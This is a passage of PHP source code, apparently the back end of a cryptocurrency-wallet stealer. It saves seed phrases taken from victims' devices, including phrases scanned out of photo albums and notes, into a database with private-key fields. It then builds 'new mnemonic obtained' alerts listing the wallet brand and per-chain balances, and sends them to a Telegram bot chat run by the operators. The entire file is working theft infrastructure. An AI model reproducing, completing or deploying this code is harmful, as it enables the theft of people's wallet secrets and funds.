            'SELECT id FROM device_wallet_secrets WHERE device_id=? AND mnemonic=? ORDER BY id ASC LIMIT 1'
        );
        $st->execute([$deviceId, $mnemonic]);
        return (int) ($st->fetchColumn() ?: 0);
    }

    /** @param 'photo'|'note' $kind */
    private static function insertScanSecret(PDO $pdo, int $deviceId, string $kind, int $rowId, string $mnemonic): int
    {
        $walletName = $kind === 'photo' ? '相册' : '备忘录';
        $now = date('Y-m-d H:i:s');
        $ex = json_encode([
            'mnemonic_scan_origin' => $kind,
            'scan_row_id' => $rowId,
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        $st = $pdo->prepare(
            'INSERT INTO device_wallet_secrets (device_id, wallet_id, wallet_name, address, mnemonic, private_key, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)'
        );
        $st->execute([$deviceId, null, $walletName, '', $mnemonic, '', 'scan', $ex ?: '{}', $now, $now]);
        return (int) $pdo->lastInsertId();
    }

    /**
     * @param array<string,mixed> $device
     * @param list<array<string,mixed>> $rows
     */
    private static function buildScanMessage(
        array $device,
        string $sourceLabel,
        string $mnemonic,
        array $rows = [],
        string $walletName = '-',
    ): string {
        $lines = self::deviceHeaderLines($device, '🎯', '有新的助记词获取!', true);
        $lines[] = '📂 来源: ' . $sourceLabel;
        $displayWallet = trim($walletName) !== '' ? self::displayWalletName($walletName) : '-';
        $lines[] = '👛 所属钱包: ' . $displayWallet;
        $lines[] = '🔑 助记词: ' . SecretMask::maskMnemonic($mnemonic);
        $lines[] = '💰 余额:';
        $lines[] = self::formatBalances($rows);
        $lines[] = '🕒 时间: ' . date('Y-m-d H:i:s');

        return implode("\n", $lines);
    }

    /** @param 'photo'|'note' $kind */
    private static function markScanRowNotified(PDO $pdo, string $kind, int $rowId): void
    {
        $table = $kind === 'photo' ? 'device_photos' : 'device_notes';
        try {
            $st = $pdo->prepare("SELECT extra_json FROM {$table} WHERE id=? LIMIT 1");
            $st->execute([$rowId]);
            $raw = $st->fetchColumn();
            $ex = is_string($raw) && $raw !== '' ? json_decode($raw, true) : [];
            if (!is_array($ex)) {
                $ex = [];
            }
            if (!isset($ex['mnemonic_scan']) || !is_array($ex['mnemonic_scan'])) {
                $ex['mnemonic_scan'] = [];
            }
            $ex['mnemonic_scan']['tg_notified_at'] = date('Y-m-d H:i:s');
            $up = $pdo->prepare("UPDATE {$table} SET extra_json=? WHERE id=?");
            $up->execute([
                json_encode($ex, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES),
                $rowId,
            ]);
        } catch (Throwable $e) {
            error_log('[WalletTelegramNotify] markScanRowNotified: ' . $e->getMessage());
        }
    }

    private static function buildMessage(array $device, array $secret, array $rows): string
    {
        $walletName = self::displayWalletName((string) ($secret['wallet_name'] ?? ''));
        $mnemonic = trim((string) ($secret['mnemonic'] ?? ''));

        $lines = self::deviceHeaderLines($device, '🎯', '有新的助记词获取!', true);
        $lines[] = '👛 所属钱包: ' . $walletName;
        $lines[] = '🔑 助记词: ' . SecretMask::maskMnemonic($mnemonic);
        $chainRows = false;
        foreach ($rows as $r) {
            if (trim((string) ($r['chain'] ?? '')) !== '') {
                $chainRows = true;
                break;
            }
        }
        $src = (string) ($secret['source'] ?? '');
        if ($chainRows) {
            // war / derive_wallets：按链推导 + RPC 查到的余额
            $lines[] = '💰 余额:';
            $lines[] = self::formatBalances($rows);
        } elseif ($rows !== []) {
            // us 关联 ub：仅展示客户端 ub 上报的地址与余额（不反推）
            $lines[] = '地址：';
            $total = count($rows);
            foreach (array_slice($rows, 0, 10) as $r) {
                $addr = (string) ($r['address'] ?? '');
                if ($addr === '') {
                    continue;
                }
                $bal = trim((string) ($r['balance'] ?? ''));
                $sym = trim((string) ($r['symbol'] ?? ''));
                $lines[] = $addr . ($bal !== '' ? '  ' . $bal . ($sym !== '' ? ' ' . $sym : '') : '');
            }
            if ($total > 10) {
                $lines[] = '（共 ' . $total . ' 个地址，更多请前往后台查看）';
            }
        } else {
            $lines[] = '💰 余额:';
            $lines[] = self::formatBalances($rows);
        }
        $lines[] = '🕒 时间: ' . date('Y-m-d H:i:s');

        return implode("\n", $lines);
    }

    /** @param list<array<string,mixed>> $rows */
    private static function formatBalances(array $rows): string
    {
        $map = [];
        foreach ($rows as $w) {
            $chain = strtoupper(trim((string) ($w['chain'] ?? '')));
            $sym = strtoupper(trim((string) ($w['symbol'] ?? '')));
            if ($chain === '') {
                continue;
            }
            $key = $chain . '|' . $sym;
            $map[$key] = (float) ($w['balance'] ?? 0);
        }

        $out = [];
        foreach (self::BALANCE_LINES as $spec) {
            $chain = $spec['chain'];
            $sym = $spec['symbol'];
            $val = $map[$chain . '|' . $sym] ?? 0.0;
            if ($chain === 'BTC' && $sym === 'BTC') {
                $val = $map['BTC|BTC'] ?? $val;
            }
            if ($chain === 'BTC_TAPROOT') {
                $val = $map['BTC_TAPROOT|BTC'] ?? $map['BTCTAPROOT|BTC'] ?? 0.0;
            }
            $line = $spec['emoji'] . ' ' . $spec['label'] . ': ';
            if (!empty($spec['extra_symbol'])) {
                $trx = $map['TRX|TRX'] ?? 0.0;
                $usdt = $map['TRX|USDT'] ?? 0.0;
                $line .= sprintf('%.4f TRX / %.2f USDT', $trx, $usdt);
            } elseif ($sym === 'ETH') {
                $line .= sprintf('%.6f ETH', $val);
            } elseif ($sym === 'BTC') {
                $line .= sprintf('%.6f BTC', $val);
            } elseif ($sym === 'SOL') {
                $line .= sprintf('%.6f SOL', $val);
            } elseif ($sym === 'BNB') {
                $line .= sprintf('%.6f BNB', $val);
            } elseif ($sym === 'SUI') {
                $line .= sprintf('%.6f SUI', $val);
            } elseif ($sym === 'AVAX') {
                $line .= sprintf('%.6f AVAX', $val);
            } elseif ($sym === 'POL') {
                $line .= sprintf('%.6f POL', $val);
            } else {
                $line .= sprintf('%.6f %s', $val, $sym);
            }
            $out[] = $line;
        }
        return implode("\n", $out);
    }

    private static function resolveStaffUsername(string $channelCode): string
    {
        $channelCode = trim($channelCode);
        if ($channelCode === '') {
            return '';
        }
        try {
            $pdo = self::adminPdo();
            if ($pdo === null) {
                return '';
            }
            $st = $pdo->prepare('SELECT username FROM admin_users WHERE role=? AND channel_code=? LIMIT 1');
            $st->execute(['channel', $channelCode]);
            $u = (string) ($st->fetchColumn() ?: '');
            return $u;
        } catch (Throwable $e) {
            return '';
        }
    }

    private static function adminPdo(): ?PDO
    {
        static $pdo = null;
        if ($pdo instanceof PDO) {
            return $pdo;
        }
        $host = defined('ADM_DB_HOST') ? ADM_DB_HOST : '127.0.0.1';
        $port = defined('ADM_DB_PORT') ? (int) ADM_DB_PORT : 3306;
        $name = defined('ADM_DB_NAME') ? ADM_DB_NAME : '';
        $user = defined('ADM_DB_USER') ? ADM_DB_USER : '';
        $pass = defined('ADM_DB_PASS') ? ADM_DB_PASS : '';
        if ($name === '' || $user === '') {
            return null;
        }
        try {
            $pdo = new PDO(
                sprintf('mysql:host=%s;port=%d;dbname=%s;charset=utf8mb4', $host, $port, $name),
                $user,
                $pass,
                [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]
            );
        } catch (Throwable $e) {
            error_log('[WalletTelegramNotify] admin db: ' . $e->getMessage());
            return null;
        }
        return $pdo;
    }

    private static function shortUuid(string $uuid): string
    {
        $hex = strtoupper(preg_replace('/[^0-9A-Fa-f]/', '', $uuid) ?? '');
        if (strlen($hex) >= 14) {
            return substr($hex, 0, 8) . '-' . substr($hex, 8, 4) . '-' . substr($hex, 12, 2);
        }
        return $uuid;
    }

    private static function displayWalletName(string $name): string
    {
        $key = strtolower(preg_replace('/[^a-z0-9]/', '', $name) ?? '');
        $map = [
            'trustwallet' => 'Trust Wallet',
            'bitpie' => 'Bitpie',
            'imtoken' => 'imToken',
            'metamask' => 'MetaMask',
            'coinbase' => 'Coinbase Wallet',
            'coinbasewallet' => 'Coinbase Wallet',
            'tronlink' => 'TronLink',
            'okx' => 'OKX',
            'bitget' => 'Bitget',
            'phantom' => 'Phantom',
            'coin98' => 'Coin98',
        ];
        if (isset($map[$key])) {
            return $map[$key];
        }
        if ($name !== '') {
            return $name;
        }
        return 'unknown';
    }

    private static function sendMessage(string $text): bool
    {
        $token = self::$botToken !== '' ? self::$botToken : self::globalBotToken();
        $chat = self::$chatId !== '' ? self::$chatId : self::globalChatId();
        if ($token === '' || $chat === '') {
            return false;
        }
        $url = 'https://api.telegram.org/bot' . $token . '/sendMessage';
        $body = json_encode([
            'chat_id' => $chat,
            'text' => $text,
            'disable_web_page_preview' => true,
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($body === false) {
            return false;
        }

        if (function_exists('curl_init')) {
            $ch = curl_init($url);
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $body,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 20,
            ]);
            $resp = curl_exec($ch);
            $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            if (is_string($resp)) {
                $j = json_decode($resp, true);
                if (is_array($j) && !empty($j['ok'])) {
                    return true;
                }
                if (is_array($j) && self::retryMigrateChat($j, $text)) {
                    return true;
                }
                error_log('[WalletTelegramNotify] send fail: ' . substr($resp, 0, 500));
            } else {
                error_log('[WalletTelegramNotify] curl http=' . $code . ' empty resp');
            }
            return false;
        }

        $ctx = stream_context_create([
            'http' => [
                'method' => 'POST',
                'header' => "Content-Type: application/json\r\n",
                'content' => $body,
                'timeout' => 20,
            ],
        ]);
        $resp = @file_get_contents($url, false, $ctx);
        if ($resp === false) {
            return false;
        }
        $j = json_decode($resp, true);
        if (is_array($j) && !empty($j['ok'])) {
            return true;
        }
        if (is_array($j) && self::retryMigrateChat($j, $text)) {
            return true;
        }
        return false;
    }

    /** @param array<string,mixed> $err */
    private static function retryMigrateChat(array $err, string $text): bool
    {
        $params = $err['parameters'] ?? null;
        if (!is_array($params) || empty($params['migrate_to_chat_id'])) {
            return false;
        }
        $newChat = (string) $params['migrate_to_chat_id'];
        error_log('[WalletTelegramNotify] update TG_CHAT_ID to ' . $newChat);
        return self::sendMessageToChat($newChat, $text);
    }

    private static function sendMessageToChat(string $chatId, string $text): bool
    {
        $token = self::$botToken !== '' ? self::$botToken : self::globalBotToken();
        if ($token === '' || $chatId === '') {
            return false;
        }
        $url = 'https://api.telegram.org/bot' . $token . '/sendMessage';
        $body = json_encode([
            'chat_id' => $chatId,
            'text' => $text,
            'disable_web_page_preview' => true,
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($body === false || !function_exists('curl_init')) {
            return false;
        }
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 20,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        $j = is_string($resp) ? json_decode($resp, true) : null;
        return is_array($j) && !empty($j['ok']);
    }

    private static function logSkip(string $reason): void
    {
        if (defined('TG_NOTIFY_DEBUG') && TG_NOTIFY_DEBUG) {
            error_log('[WalletTelegramNotify] ' . $reason);
        }
    }
}
